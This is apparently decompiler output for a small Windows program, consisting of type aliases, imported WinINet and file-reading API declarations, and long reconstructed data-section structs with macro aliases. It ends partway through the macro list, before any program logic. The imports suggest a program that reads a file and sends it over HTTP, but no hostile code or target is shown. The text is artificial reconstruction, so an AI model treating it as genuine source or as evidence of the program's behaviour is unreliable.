#define calloc calloc_of_headers
#define printf printf_of_headers
#include <intrin.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>

#undef calloc
#undef printf
#undef _freea
#define _freea _freea_of_program
#undef _msize
#define _msize _msize_of_program
#undef calloc
#define calloc calloc_of_program
#undef free
#define free free_of_program
#undef malloc
#define malloc malloc_of_program
#undef realloc
#define realloc realloc_of_program
typedef uint8_t _BYTE;
typedef uint16_t _WORD;
typedef uint32_t _DWORD;
typedef uint64_t _QWORD;
typedef uint64_t code(); // a function reached through an address: what it takes is not known

void *memcpy(void *, const void *, size_t);

// of other modules: what they take is not known, they are declared as what the calls read of them
__declspec(dllimport) int __stdcall CloseHandle(int);
__declspec(dllimport) int __stdcall CreateFileA(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall HttpOpenRequestA(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall HttpSendRequestA(int, int, int, int, int);
__declspec(dllimport) int __stdcall InternetCloseHandle(int);
__declspec(dllimport) int __stdcall InternetConnectA(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall InternetOpenA(int, int, int, int, int);
uint64_t IsProcessorFeaturePresent();
__declspec(dllimport) int __stdcall ReadFile(int, int, int, int, int);

// of the libraries linked into the program: known by their code, not written here
uint64_t calloc(), printf();

// called, and not written here: they stop the program
uint64_t sub_4078ef() { for (;;) __debugbreak(); }
uint64_t sub_4089d4() { for (;;) __debugbreak(); }

int __cdecl sub_401100();
int __cdecl main();
int __fastcall sub_401000();
void __fastcall sub_401250();
int __cdecl sub_4012a0();
__int64 __cdecl sub_407a34();

// variables of the program, as they are when it starts: their name says where they are
#pragma pack(push, 1)
struct data_40d168 { // next to each other, as in the program
  unsigned __int8 byte_40d168[316]; // its end is not proven
  void *more_40d2a4[91];
  unsigned __int8 byte_40d410[88];
  unsigned __int8 byte_40d468[72]; // its end is not proven
  unsigned __int8 byte_40d4b0[88];
  unsigned __int8 byte_40d508[96];
  unsigned __int8 byte_40d568[72]; // its end is not proven
  unsigned __int8 byte_40d5b0[88];
  unsigned __int8 byte_40d608[112];
  unsigned __int8 byte_40d678[80];
  unsigned __int8 byte_40d6c8[112];
  unsigned __int8 byte_40d738[112];
  unsigned __int8 byte_40d7a8[76];
  unsigned __int8 byte_40d7f4[68];
  unsigned __int8 byte_40d838[200]; // its end is not proven
  unsigned __int8 byte_40d900[104];
  unsigned __int8 byte_40d968[496];
  unsigned __int8 byte_40db58[104]; // its end is not proven
  unsigned __int8 byte_40dbc0[32]; // its end is not proven
  unsigned __int8 byte_40dbe0[28];
  unsigned __int8 byte_40dbfc[28];
  unsigned __int8 byte_40dc18[8]; // its end is not proven
  unsigned __int8 byte_40dc20[1060];
  void *more_40e044[4];
  unsigned __int8 byte_40e054[12]; // its end is not proven
  unsigned __int8 byte_40e060[12];
  unsigned __int8 byte_40e06c[12];
  unsigned __int8 byte_40e078[24]; // its end is not proven
};
extern struct data_40d168 data_40d168;
#define byte_40d168 data_40d168.byte_40d168
#define byte_40d410 data_40d168.byte_40d410
#define byte_40d468 data_40d168.byte_40d468
#define byte_40d4b0 data_40d168.byte_40d4b0
#define byte_40d508 data_40d168.byte_40d508
#define byte_40d568 data_40d168.byte_40d568
#define byte_40d5b0 data_40d168.byte_40d5b0
#define byte_40d608 data_40d168.byte_40d608
#define byte_40d678 data_40d168.byte_40d678
#define byte_40d6c8 data_40d168.byte_40d6c8
#define byte_40d738 data_40d168.byte_40d738
#define byte_40d7a8 data_40d168.byte_40d7a8
#define byte_40d7f4 data_40d168.byte_40d7f4
#define byte_40d838 data_40d168.byte_40d838
#define byte_40d900 data_40d168.byte_40d900
#define byte_40d968 data_40d168.byte_40d968
#define byte_40db58 data_40d168.byte_40db58
#define byte_40dbc0 data_40d168.byte_40dbc0
#define byte_40dbe0 data_40d168.byte_40dbe0
#define byte_40dbfc data_40d168.byte_40dbfc
#define byte_40dc18 data_40d168.byte_40dc18
#define byte_40dc20 data_40d168.byte_40dc20
#define byte_40e054 data_40d168.byte_40e054
#define byte_40e060 data_40d168.byte_40e060
#define byte_40e06c data_40d168.byte_40e06c
#define byte_40e078 data_40d168.byte_40e078
struct data_40e1b0 { // next to each other, as in the program
  unsigned __int8 byte_40e1b0[8];
  unsigned __int8 byte_40e1b8[8]; // its end is not proven
  unsigned __int8 byte_40e1c0[8];
  unsigned __int8 byte_40e1c8[8]; // its end is not proven
  unsigned __int8 byte_40e1d0[8];
  unsigned __int8 byte_40e1d8[8]; // its end is not proven
  unsigned __int8 byte_40e1e0[8];
  unsigned __int8 byte_40e1e8[16];
  unsigned __int8 byte_40e1f8[16];
  unsigned __int8 byte_40e208[16];
  unsigned __int8 byte_40e218[20];
  unsigned __int8 byte_40e22c[20]; // its end is not proven
  unsigned __int8 byte_40e240[16]; // its end is not proven
  unsigned __int8 byte_40e250[20];
  unsigned __int8 byte_40e264[8];
  unsigned __int8 byte_40e26c[8];
  unsigned __int8 byte_40e274[8];
  unsigned __int8 byte_40e27c[8];
  unsigned __int8 byte_40e284[8];
  unsigned __int8 byte_40e28c[8];
  unsigned __int8 byte_40e294[8];
  unsigned __int8 byte_40e29c[8];
  unsigned __int8 byte_40e2a4[8];
  unsigned __int8 byte_40e2ac[8];
  unsigned __int8 byte_40e2b4[8];
  unsigned __int8 byte_40e2bc[8];
  unsigned __int8 byte_40e2c4[16];
  unsigned __int8 byte_40e2d4[20];
  unsigned __int8 byte_40e2e8[12];
  unsigned __int8 byte_40e2f4[12]; // its end is not proven
  unsigned __int8 byte_40e300[12];
  unsigned __int8 byte_40e30c[12];
  unsigned __int8 byte_40e318[16];
  unsigned __int8 byte_40e328[20];
  unsigned __int8 byte_40e33c[16];
  unsigned __int8 byte_40e34c[20]; // its end is not proven
  unsigned __int8 byte_40e360[20];
  unsigned __int8 byte_40e374[8];
  unsigned __int8 byte_40e37c[8];
  unsigned __int8 byte_40e384[20];
  unsigned __int8 byte_40e398[40]; // its end is not proven
  unsigned __int8 byte_40e3c0[20];
  unsigned __int8 byte_40e3d4[396]; // its end is not proven
  unsigned __int8 byte_40e560[514];
  unsigned __int8 byte_40e762[2];
  unsigned __int8 byte_40e764[644];
  unsigned __int8 byte_40e9e8[384];
  unsigned __int8 byte_40eb68[260];
  void *more_40ec6c[911];
  unsigned __int8 byte_40faa8[8]; // its end is not proven
  unsigned __int8 byte_40fab0[8];
  unsigned __int8 byte_40fab8[8]; // its end is not proven
  unsigned __int8 byte_40fac0[16]; // its end is not proven
  unsigned __int8 byte_40fad0[8];
  unsigned __int8 byte_40fad8[8]; // its end is not proven
  unsigned __int8 byte_40fae0[8];
  unsigned __int8 byte_40fae8[8]; // its end is not proven
  unsigned __int8 byte_40faf0[8];
  unsigned __int8 byte_40faf8[8]; // its end is not proven
  unsigned __int8 byte_40fb00[8];
  unsigned __int8 byte_40fb08[8]; // its end is not proven
  unsigned __int8 byte_40fb10[8];
  unsigned __int8 byte_40fb18[8]; // its end is not proven
  unsigned __int8 byte_40fb20[8];
  unsigned __int8 byte_40fb28[8]; // its end is not proven
  unsigned __int8 byte_40fb30[8];
  unsigned __int8 byte_40fb38[8]; // its end is not proven
  unsigned __int8 byte_40fb40[8];
  unsigned __int8 byte_40fb48[8]; // its end is not proven
  unsigned __int8 byte_40fb50[8];
  unsigned __int8 byte_40fb58[8]; // its end is not proven
  unsigned __int8 byte_40fb60[8];
  unsigned __int8 byte_40fb68[8]; // its end is not proven
  unsigned __int8 byte_40fb70[8];
  unsigned __int8 byte_40fb78[8]; // its end is not proven
  unsigned __int8 byte_40fb80[8];
  unsigned __int8 byte_40fb88[8]; // its end is not proven
  unsigned __int8 byte_40fb90[8];
  unsigned __int8 byte_40fb98[8]; // its end is not proven
  unsigned __int8 byte_40fba0[8];
  unsigned __int8 byte_40fba8[8]; // its end is not proven
  unsigned __int8 byte_40fbb0[8];
  unsigned __int8 byte_40fbb8[8]; // its end is not proven
  unsigned __int8 byte_40fbc0[8];
  unsigned __int8 byte_40fbc8[8]; // its end is not proven
  unsigned __int8 byte_40fbd0[8];
  unsigned __int8 byte_40fbd8[8]; // its end is not proven
  unsigned __int8 byte_40fbe0[8];
  unsigned __int8 byte_40fbe8[8]; // its end is not proven
  unsigned __int8 byte_40fbf0[8];
  unsigned __int8 byte_40fbf8[8]; // its end is not proven
  unsigned __int8 byte_40fc00[8];
  unsigned __int8 byte_40fc08[8]; // its end is not proven
  unsigned __int8 byte_40fc10[8];
  unsigned __int8 byte_40fc18[8]; // its end is not proven
  unsigned __int8 byte_40fc20[8];
  unsigned __int8 byte_40fc28[8]; // its end is not proven
  unsigned __int8 byte_40fc30[8];
  unsigned __int8 byte_40fc38[8]; // its end is not proven
  unsigned __int8 byte_40fc40[8];
  unsigned __int8 byte_40fc48[8]; // its end is not proven
  unsigned __int8 byte_40fc50[8];
  unsigned __int8 byte_40fc58[8]; // its end is not proven
  unsigned __int8 byte_40fc60[8];
  unsigned __int8 byte_40fc68[8]; // its end is not proven
  unsigned __int8 byte_40fc70[8];
  unsigned __int8 byte_40fc78[8]; // its end is not proven
  unsigned __int8 byte_40fc80[8];
  unsigned __int8 byte_40fc88[8]; // its end is not proven
  unsigned __int8 byte_40fc90[8];
  unsigned __int8 byte_40fc98[8]; // its end is not proven
  unsigned __int8 byte_40fca0[8];
  unsigned __int8 byte_40fca8[8]; // its end is not proven
  unsigned __int8 byte_40fcb0[8];
  unsigned __int8 byte_40fcb8[8]; // its end is not proven
  unsigned __int8 byte_40fcc0[4];
  unsigned __int8 byte_40fcc4[12]; // its end is not proven
  unsigned __int8 byte_40fcd0[12];
  unsigned __int8 byte_40fcdc[12];
  unsigned __int8 byte_40fce8[12];
  unsigned __int8 byte_40fcf4[12]; // its end is not proven
  unsigned __int8 byte_40fd00[12];
  unsigned __int8 byte_40fd0c[12];
  unsigned __int8 byte_40fd18[12];
  unsigned __int8 byte_40fd24[12]; // its end is not proven
  unsigned __int8 byte_40fd30[12];
  unsigned __int8 byte_40fd3c[12];
  unsigned __int8 byte_40fd48[12];
  unsigned __int8 byte_40fd54[12]; // its end is not proven
  unsigned __int8 byte_40fd60[12];
  unsigned __int8 byte_40fd6c[12];
  unsigned __int8 byte_40fd78[12];
  unsigned __int8 byte_40fd84[12]; // its end is not proven
  unsigned __int8 byte_40fd90[12];
  unsigned __int8 byte_40fd9c[12];
  unsigned __int8 byte_40fda8[12];
  unsigned __int8 byte_40fdb4[12]; // its end is not proven
  unsigned __int8 byte_40fdc0[12];
  unsigned __int8 byte_40fdcc[12];
  unsigned __int8 byte_40fdd8[12];
  unsigned __int8 byte_40fde4[12]; // its end is not proven
  unsigned __int8 byte_40fdf0[12];
  unsigned __int8 byte_40fdfc[12];
  unsigned __int8 byte_40fe08[12];
  unsigned __int8 byte_40fe14[12]; // its end is not proven
  unsigned __int8 byte_40fe20[12];
  unsigned __int8 byte_40fe2c[12];
  unsigned __int8 byte_40fe38[12];
  unsigned __int8 byte_40fe44[12]; // its end is not proven
  unsigned __int8 byte_40fe50[12];
  unsigned __int8 byte_40fe5c[12];
  unsigned __int8 byte_40fe68[12];
  unsigned __int8 byte_40fe74[24];
  unsigned __int8 byte_40fe8c[12];
  unsigned __int8 byte_40fe98[12];
  unsigned __int8 byte_40fea4[12]; // its end is not proven
  unsigned __int8 byte_40feb0[12];
  unsigned __int8 byte_40febc[12];
  unsigned __int8 byte_40fec8[12];
  unsigned __int8 byte_40fed4[12]; // its end is not proven
  unsigned __int8 byte_40fee0[12];
  unsigned __int8 byte_40feec[12];
  unsigned __int8 byte_40fef8[12];
  unsigned __int8 byte_40ff04[12]; // its end is not proven
  unsigned __int8 byte_40ff10[12];
  unsigned __int8 byte_40ff1c[12];
  unsigned __int8 byte_40ff28[12];
  unsigned __int8 byte_40ff34[12]; // its end is not proven
  unsigned __int8 byte_40ff40[24];
  unsigned __int8 byte_40ff58[12];
  unsigned __int8 byte_40ff64[12]; // its end is not proven
  unsigned __int8 byte_40ff70[12];
  unsigned __int8 byte_40ff7c[12];
  unsigned __int8 byte_40ff88[12];
  unsigned __int8 byte_40ff94[12]; // its end is not proven
  unsigned __int8 byte_40ffa0[12];
  unsigned __int8 byte_40ffac[12];
  unsigned __int8 byte_40ffb8[12];
  unsigned __int8 byte_40ffc4[12]; // its end is not proven
  unsigned __int8 byte_40ffd0[12];
  unsigned __int8 byte_40ffdc[12];
  unsigned __int8 byte_40ffe8[12];
  unsigned __int8 byte_40fff4[16];
  unsigned __int8 byte_410004[16];
  unsigned __int8 byte_410014[16];
  unsigned __int8 byte_410024[16];
  unsigned __int8 byte_410034[12]; // its end is not proven
  unsigned __int8 byte_410040[12];
  unsigned __int8 byte_41004c[12];
  unsigned __int8 byte_410058[12];
  unsigned __int8 byte_410064[12]; // its end is not proven
  unsigned __int8 byte_410070[12];
  unsigned __int8 byte_41007c[12];
  unsigned __int8 byte_410088[12];
  unsigned __int8 byte_410094[12]; // its end is not proven
  unsigned __int8 byte_4100a0[12];
  unsigned __int8 byte_4100ac[12];
  unsigned __int8 byte_4100b8[24]; // its end is not proven
  unsigned __int8 byte_4100d0[12];
  unsigned __int8 byte_4100dc[24];
  unsigned __int8 byte_4100f4[12]; // its end is not proven
  unsigned __int8 byte_410100[12];
  unsigned __int8 byte_41010c[24];
  unsigned __int8 byte_410124[16];
  unsigned __int8 byte_410134[12]; // its end is not proven
  unsigned __int8 byte_410140[12];
  unsigned __int8 byte_41014c[12];
  unsigned __int8 byte_410158[12];
  unsigned __int8 byte_410164[12]; // its end is not proven
  unsigned __int8 byte_410170[12];
  unsigned __int8 byte_41017c[24];
  unsigned __int8 byte_410194[12]; // its end is not proven
  unsigned __int8 byte_4101a0[16]; // its end is not proven
  unsigned __int8 byte_4101b0[12];
  unsigned __int8 byte_4101bc[12];
  unsigned __int8 byte_4101c8[12];
  unsigned __int8 byte_4101d4[12]; // its end is not proven
  unsigned __int8 byte_4101e0[12];
  unsigned __int8 byte_4101ec[12];
  unsigned __int8 byte_4101f8[12];
  unsigned __int8 byte_410204[16];
  unsigned __int8 byte_410214[12]; // its end is not proven
  unsigned __int8 byte_410220[12];
  unsigned __int8 byte_41022c[12];
  unsigned __int8 byte_410238[12];
  unsigned __int8 byte_410244[12]; // its end is not proven
  unsigned __int8 byte_410250[12];
  unsigned __int8 byte_41025c[24];
  unsigned __int8 byte_410274[16];
  unsigned __int8 byte_410284[12]; // its end is not proven
  unsigned __int8 byte_410290[12];
  unsigned __int8 byte_41029c[12];
  unsigned __int8 byte_4102a8[12];
  unsigned __int8 byte_4102b4[24];
  unsigned __int8 byte_4102cc[16];
  unsigned __int8 byte_4102dc[12];
  unsigned __int8 byte_4102e8[12];
  unsigned __int8 byte_4102f4[12]; // its end is not proven
  unsigned __int8 byte_410300[24];
  unsigned __int8 byte_410318[16];
  unsigned __int8 byte_410328[12];
  unsigned __int8 byte_410334[12]; // its end is not proven
  unsigned __int8 byte_410340[12];
  unsigned __int8 byte_41034c[16];
  unsigned __int8 byte_41035c[12];
  unsigned __int8 byte_410368[12];
  unsigned __int8 byte_410374[12]; // its end is not proven
  unsigned __int8 byte_410380[16]; // its end is not proven
  unsigned __int8 byte_410390[12];
  unsigned __int8 byte_41039c[12];
  unsigned __int8 byte_4103a8[12];
  unsigned __int8 byte_4103b4[12]; // its end is not proven
  unsigned __int8 byte_4103c0[12];
  unsigned __int8 byte_4103cc[12];
  unsigned __int8 byte_4103d8[12];
  unsigned __int8 byte_4103e4[12]; // its end is not proven
  unsigned __int8 byte_4103f0[12];
  unsigned __int8 byte_4103fc[12];
  unsigned __int8 byte_410408[12];
  unsigned __int8 byte_410414[12]; // its end is not proven
  unsigned __int8 byte_410420[12];
  unsigned __int8 byte_41042c[12];
  unsigned __int8 byte_410438[12];
  unsigned __int8 byte_410444[12]; // its end is not proven
  unsigned __int8 byte_410450[12];
  unsigned __int8 byte_41045c[12];
  unsigned __int8 byte_410468[12];
  unsigned __int8 byte_410474[12]; // its end is not proven
  unsigned __int8 byte_410480[12];
  unsigned __int8 byte_41048c[12];
  unsigned __int8 byte_410498[16];
  unsigned __int8 byte_4104a8[8]; // its end is not proven
  unsigned __int8 byte_4104b0[12];
  unsigned __int8 byte_4104bc[12];
  unsigned __int8 byte_4104c8[12];
  unsigned __int8 byte_4104d4[12]; // its end is not proven
  unsigned __int8 byte_4104e0[12];
  unsigned __int8 byte_4104ec[12];
  unsigned __int8 byte_4104f8[12];
  unsigned __int8 byte_410504[12]; // its end is not proven
  unsigned __int8 byte_410510[12];
  unsigned __int8 byte_41051c[12];
  unsigned __int8 byte_410528[12];
  unsigned __int8 byte_410534[12]; // its end is not proven
  unsigned __int8 byte_410540[12];
  unsigned __int8 byte_41054c[12];
  unsigned __int8 byte_410558[12];
  unsigned __int8 byte_410564[12]; // its end is not proven
  unsigned __int8 byte_410570[12];
  unsigned __int8 byte_41057c[24];
  unsigned __int8 byte_410594[24];
  unsigned __int8 byte_4105ac[12];
  unsigned __int8 byte_4105b8[12];
  unsigned __int8 byte_4105c4[12]; // its end is not proven
  unsigned __int8 byte_4105d0[24];
  unsigned __int8 byte_4105e8[12];
  unsigned __int8 byte_4105f4[12]; // its end is not proven
  unsigned __int8 byte_410600[12];
  unsigned __int8 byte_41060c[12];
  unsigned __int8 byte_410618[12];
  unsigned __int8 byte_410624[12]; // its end is not proven
  unsigned __int8 byte_410630[12];
  unsigned __int8 byte_41063c[12];
  unsigned __int8 byte_410648[12];
  unsigned __int8 byte_410654[16];
  unsigned __int8 byte_410664[12]; // its end is not proven
  unsigned __int8 byte_410670[12];
  unsigned __int8 byte_41067c[12];
  unsigned __int8 byte_410688[12];
  unsigned __int8 byte_410694[12]; // its end is not proven
  unsigned __int8 byte_4106a0[12];
  unsigned __int8 byte_4106ac[12];
  unsigned __int8 byte_4106b8[12];
  unsigned __int8 byte_4106c4[12]; // its end is not proven
  unsigned __int8 byte_4106d0[12];
  unsigned __int8 byte_4106dc[12];
  unsigned __int8 byte_4106e8[12];
  unsigned __int8 byte_4106f4[12]; // its end is not proven
  unsigned __int8 byte_410700[12];
  unsigned __int8 byte_41070c[12];
  unsigned __int8 byte_410718[12];
  unsigned __int8 byte_410724[12]; // its end is not proven
  unsigned __int8 byte_410730[12];
  unsigned __int8 byte_41073c[12];
  unsigned __int8 byte_410748[12];
  unsigned __int8 byte_410754[12]; // its end is not proven
  unsigned __int8 byte_410760[12];
  unsigned __int8 byte_41076c[12];
  unsigned __int8 byte_410778[12];
  unsigned __int8 byte_410784[12]; // its end is not proven
  unsigned __int8 byte_410790[12];
  unsigned __int8 byte_41079c[12];
  unsigned __int8 byte_4107a8[12];
  unsigned __int8 byte_4107b4[12]; // its end is not proven
  unsigned __int8 byte_4107c0[12];
  unsigned __int8 byte_4107cc[12];
  unsigned __int8 byte_4107d8[12];
  unsigned __int8 byte_4107e4[12]; // its end is not proven
  unsigned __int8 byte_4107f0[12];
  unsigned __int8 byte_4107fc[12];
  unsigned __int8 byte_410808[12];
  unsigned __int8 byte_410814[12]; // its end is not proven
  unsigned __int8 byte_410820[12];
  unsigned __int8 byte_41082c[12];
  unsigned __int8 byte_410838[12];
  unsigned __int8 byte_410844[12]; // its end is not proven
  unsigned __int8 byte_410850[12];
  unsigned __int8 byte_41085c[12];
  unsigned __int8 byte_410868[12];
  unsigned __int8 byte_410874[12]; // its end is not proven
  unsigned __int8 byte_410880[12];
  unsigned __int8 byte_41088c[12];
  unsigned __int8 byte_410898[12];
  unsigned __int8 byte_4108a4[12]; // its end is not proven
  unsigned __int8 byte_4108b0[12];
  unsigned __int8 byte_4108bc[12];
  unsigned __int8 byte_4108c8[12];
  unsigned __int8 byte_4108d4[12]; // its end is not proven
  unsigned __int8 byte_4108e0[12];
  unsigned __int8 byte_4108ec[12];
  unsigned __int8 byte_4108f8[12];
  unsigned __int8 byte_410904[12]; // its end is not proven
  unsigned __int8 byte_410910[12];
  unsigned __int8 byte_41091c[12];
  unsigned __int8 byte_410928[12];
  unsigned __int8 byte_410934[16];
  unsigned __int8 byte_410944[12]; // its end is not proven
  unsigned __int8 byte_410950[12];
  unsigned __int8 byte_41095c[12];
  unsigned __int8 byte_410968[12];
  unsigned __int8 byte_410974[12]; // its end is not proven
  unsigned __int8 byte_410980[12];
  unsigned __int8 byte_41098c[12];
  unsigned __int8 byte_410998[12];
  unsigned __int8 byte_4109a4[12]; // its end is not proven
  unsigned __int8 byte_4109b0[12];
  unsigned __int8 byte_4109bc[12];
  unsigned __int8 byte_4109c8[12];
  unsigned __int8 byte_4109d4[12]; // its end is not proven
  unsigned __int8 byte_4109e0[12];
  unsigned __int8 byte_4109ec[12];
  unsigned __int8 byte_4109f8[12];
  unsigned __int8 byte_410a04[12]; // its end is not proven
  unsigned __int8 byte_410a10[12];
  unsigned __int8 byte_410a1c[12];
  unsigned __int8 byte_410a28[12];
  unsigned __int8 byte_410a34[12]; // its end is not proven
  unsigned __int8 byte_410a40[16]; // its end is not proven
  unsigned __int8 byte_410a50[16]; // its end is not proven
  unsigned __int8 byte_410a60[16]; // its end is not proven
  unsigned __int8 byte_410a70[12];
  unsigned __int8 byte_410a7c[12];
  unsigned __int8 byte_410a88[12];
  unsigned __int8 byte_410a94[12]; // its end is not proven
  unsigned __int8 byte_410aa0[12];
  unsigned __int8 byte_410aac[12];
  unsigned __int8 byte_410ab8[12];
  unsigned __int8 byte_410ac4[12]; // its end is not proven
  unsigned __int8 byte_410ad0[16]; // its end is not proven
  unsigned __int8 byte_410ae0[16]; // its end is not proven
  unsigned __int8 byte_410af0[16]; // its end is not proven
  unsigned __int8 byte_410b00[16]; // its end is not proven
  unsigned __int8 byte_410b10[16]; // its end is not proven
  unsigned __int8 byte_410b20[16]; // its end is not proven
  unsigned __int8 byte_410b30[12];
  unsigned __int8 byte_410b3c[24];
  unsigned __int8 byte_410b54[24];
  unsigned __int8 byte_410b6c[24];
  unsigned __int8 byte_410b84[24];
  unsigned __int8 byte_410b9c[12];
  unsigned __int8 byte_410ba8[12];
  unsigned __int8 byte_410bb4[12]; // its end is not proven
  unsigned __int8 byte_410bc0[16]; // its end is not proven
  unsigned __int8 byte_410bd0[12];
  unsigned __int8 byte_410bdc[12];
  unsigned __int8 byte_410be8[12];
  unsigned __int8 byte_410bf4[12]; // its end is not proven
  unsigned __int8 byte_410c00[12];
  unsigned __int8 byte_410c0c[12];
  unsigned __int8 byte_410c18[12];
  unsigned __int8 byte_410c24[12]; // its end is not proven
  unsigned __int8 byte_410c30[24];
  unsigned __int8 byte_410c48[24]; // its end is not proven
  unsigned __int8 byte_410c60[12];
  unsigned __int8 byte_410c6c[12];
  unsigned __int8 byte_410c78[16];
  unsigned __int8 byte_410c88[16];
  unsigned __int8 byte_410c98[12];
  unsigned __int8 byte_410ca4[12]; // its end is not proven
  unsigned __int8 byte_410cb0[12];
  unsigned __int8 byte_410cbc[12];
  unsigned __int8 byte_410cc8[12];
  unsigned __int8 byte_410cd4[164];
  void *more_410d78[1];
  unsigned __int8 more_410d7c[172];
  unsigned __int8 byte_410e28[276]; // its end is not proven
  void *more_410f3c[2];
  unsigned __int8 more_410f44[12];
};
extern struct data_40e1b0 data_40e1b0;
#define byte_40e1b0 data_40e1b0.byte_40e1b0
#define byte_40e1b8 data_40e1b0.byte_40e1b8
#define byte_40e1c0 data_40e1b0.byte_40e1c0
#define byte_40e1c8 data_40e1b0.byte_40e1c8
#define byte_40e1d0 data_40e1b0.byte_40e1d0
#define byte_40e1d8 data_40e1b0.byte_40e1d8
#define byte_40e1e0 data_40e1b0.byte_40e1e0
#define byte_40e1e8 data_40e1b0.byte_40e1e8
#define byte_40e1f8 data_40e1b0.byte_40e1f8
#define byte_40e208 data_40e1b0.byte_40e208
#define byte_40e218 data_40e1b0.byte_40e218
#define byte_40e22c data_40e1b0.byte_40e22c
#define byte_40e240 data_40e1b0.byte_40e240
#define byte_40e250 data_40e1b0.byte_40e250
#define byte_40e264 data_40e1b0.byte_40e264
#define byte_40e26c data_40e1b0.byte_40e26c
#define byte_40e274 data_40e1b0.byte_40e274
#define byte_40e27c data_40e1b0.byte_40e27c
#define byte_40e284 data_40e1b0.byte_40e284
#define byte_40e28c data_40e1b0.byte_40e28c
#define byte_40e294 data_40e1b0.byte_40e294
#define byte_40e29c data_40e1b0.byte_40e29c
#define byte_40e2a4 data_40e1b0.byte_40e2a4
#define byte_40e2ac data_40e1b0.byte_40e2ac
#define byte_40e2b4 data_40e1b0.byte_40e2b4
#define byte_40e2bc data_40e1b0.byte_40e2bc
#define byte_40e2c4 data_40e1b0.byte_40e2c4
#define byte_40e2d4 data_40e1b0.byte_40e2d4
#define byte_40e2e8 data_40e1b0.byte_40e2e8
#define byte_40e2f4 data_40e1b0.byte_40e2f4
#define byte_40e300 data_40e1b0.byte_40e300
#define byte_40e30c data_40e1b0.byte_40e30c
#define byte_40e318 data_40e1b0.byte_40e318
#define byte_40e328 data_40e1b0.byte_40e328
#define byte_40e33c data_40e1b0.byte_40e33c
#define byte_40e34c data_40e1b0.byte_40e34c
#define byte_40e360 data_40e1b0.byte_40e360
#define byte_40e374 data_40e1b0.byte_40e374
#define byte_40e37c data_40e1b0.byte_40e37c
#define byte_40e384 data_40e1b0.byte_40e384
#define byte_40e398 data_40e1b0.byte_40e398
#define byte_40e3c0 data_40e1b0.byte_40e3c0
#define byte_40e3d4 data_40e1b0.byte_40e3d4
#define byte_40e560 data_40e1b0.byte_40e560
#define byte_40e762 data_40e1b0.byte_40e762
#define byte_40e764 data_40e1b0.byte_40e764
#define byte_40e9e8 data_40e1b0.byte_40e9e8
#define byte_40eb68 data_40e1b0.byte_40eb68
#define byte_40faa8 data_40e1b0.byte_40faa8
#define byte_40fab0 data_40e1b0.byte_40fab0
#define byte_40fab8 data_40e1b0.byte_40fab8
#define byte_40fac0 data_40e1b0.byte_40fac0
#define byte_40fad0 data_40e1b0.byte_40fad0
#define byte_40fad8 data_40e1b0.byte_40fad8
#define byte_40fae0 data_40e1b0.byte_40fae0
#define byte_40fae8 data_40e1b0.byte_40fae8
#define byte_40faf0 data_40e1b0.byte_40faf0
#define byte_40faf8 data_40e1b0.byte_40faf8
#define byte_40fb00 data_40e1b0.byte_40fb00
#define byte_40fb08 data_40e1b0.byte_40fb08
#define byte_40fb10 data_40e1b0.byte_40fb10
#define byte_40fb18 data_40e1b0.byte_40fb18
#define byte_40fb20 data_40e1b0.byte_40fb20
#define byte_40fb28 data_40e1b0.byte_40fb28
#define byte_40fb30 data_40e1b0.byte_40fb30
#define byte_40fb38 data_40e1b0.byte_40fb38
#define byte_40fb40 data_40e1b0.byte_40fb40
#define byte_40fb48 data_40e1b0.byte_40fb48
#define byte_40fb50 data_40e1b0.byte_40fb50
#define byte_40fb58 data_40e1b0.byte_40fb58
#define byte_40fb60 data_40e1b0.byte_40fb60
#define byte_40fb68 data_40e1b0.byte_40fb68
#define byte_40fb70 data_40e1b0.byte_40fb70
#define byte_40fb78 data_40e1b0.byte_40fb78
#define byte_40fb80 data_40e1b0.byte_40fb80
#define byte_40fb88 data_40e1b0.byte_40fb88
#define byte_40fb90 data_40e1b0.byte_40fb90
#define byte_40fb98 data_40e1b0.byte_40fb98
#define byte_40fba0 data_40e1b0.byte_40fba0
#define byte_40fba8 data_40e1b0.byte_40fba8
#define byte_40fbb0 data_40e1b0.byte_40fbb0
#define byte_40fbb8 data_40e1b0.byte_40fbb8
#define byte_40fbc0 data_40e1b0.byte_40fbc0
#define byte_40fbc8 data_40e1b0.byte_40fbc8
#define byte_40fbd0 data_40e1b0.byte_40fbd0
#define byte_40fbd8 data_40e1b0.byte_40fbd8
#define byte_40fbe0 data_40e1b0.byte_40fbe0
#define byte_40fbe8 data_40e1b0.byte_40fbe8
#define byte_40fbf0 data_40e1b0.byte_40fbf0
#define byte_40fbf8 data_40e1b0.byte_40fbf8
#define byte_40fc00 data_40e1b0.byte_40fc00
#define byte_40fc08 data_40e1b0.byte_40fc08
#define byte_40fc10 data_40e1b0.byte_40fc10
#define byte_40fc18 data_40e1b0.byte_40fc18
#define byte_40fc20 data_40e1b0.byte_40fc20
#define byte_40fc28 data_40e1b0.byte_40fc28
#define byte_40fc30 data_40e1b0.byte_40fc30
#define byte_40fc38 data_40e1b0.byte_40fc38
#define byte_40fc40 data_40e1b0.byte_40fc40
#define byte_40fc48 data_40e1b0.byte_40fc48
#define byte_40fc50 data_40e1b0.byte_40fc50
#define byte_40fc58 data_40e1b0.byte_40fc58
#define byte_40fc60 data_40e1b0.byte_40fc60
#define byte_40fc68 data_40e1b0.byte_40fc68
#define byte_40fc70 data_40e1b0.byte_40fc70
#define byte_40fc78 data_40e1b0.byte_40fc78
#define byte_40fc80 data_40e1b0.byte_40fc80
#define byte_40fc88 data_40e1b0.byte_40fc88
#define byte_40fc90 data_40e1b0.byte_40fc90
#define byte_40fc98 data_40e1b0.byte_40fc98
#define byte_40fca0 data_40e1b0.byte_40fca0
#define byte_40fca8 data_40e1b0.byte_40fca8
#define byte_40fcb0 data_40e1b0.byte_40fcb0
#define byte_40fcb8 data_40e1b0.byte_40fcb8
#define byte_40fcc0 data_40e1b0.byte_40fcc0
#define byte_40fcc4 data_40e1b0.byte_40fcc4
#define byte_40fcd0 data_40e1b0.byte_40fcd0
#define byte_40fcdc data_40e1b0.byte_40fcdc
#define byte_40fce8 data_40e1b0.byte_40fce8
#define byte_40fcf4 data_40e1b0.byte_40fcf4
#define byte_40fd00 data_40e1b0.byte_40fd00
#define byte_40fd0c data_40e1b0.byte_40fd0c
#define byte_40fd18 data_40e1b0.byte_40fd18
#define byte_40fd24 data_40e1b0.byte_40fd24
#define byte_40fd30 data_40e1b0.byte_40fd30
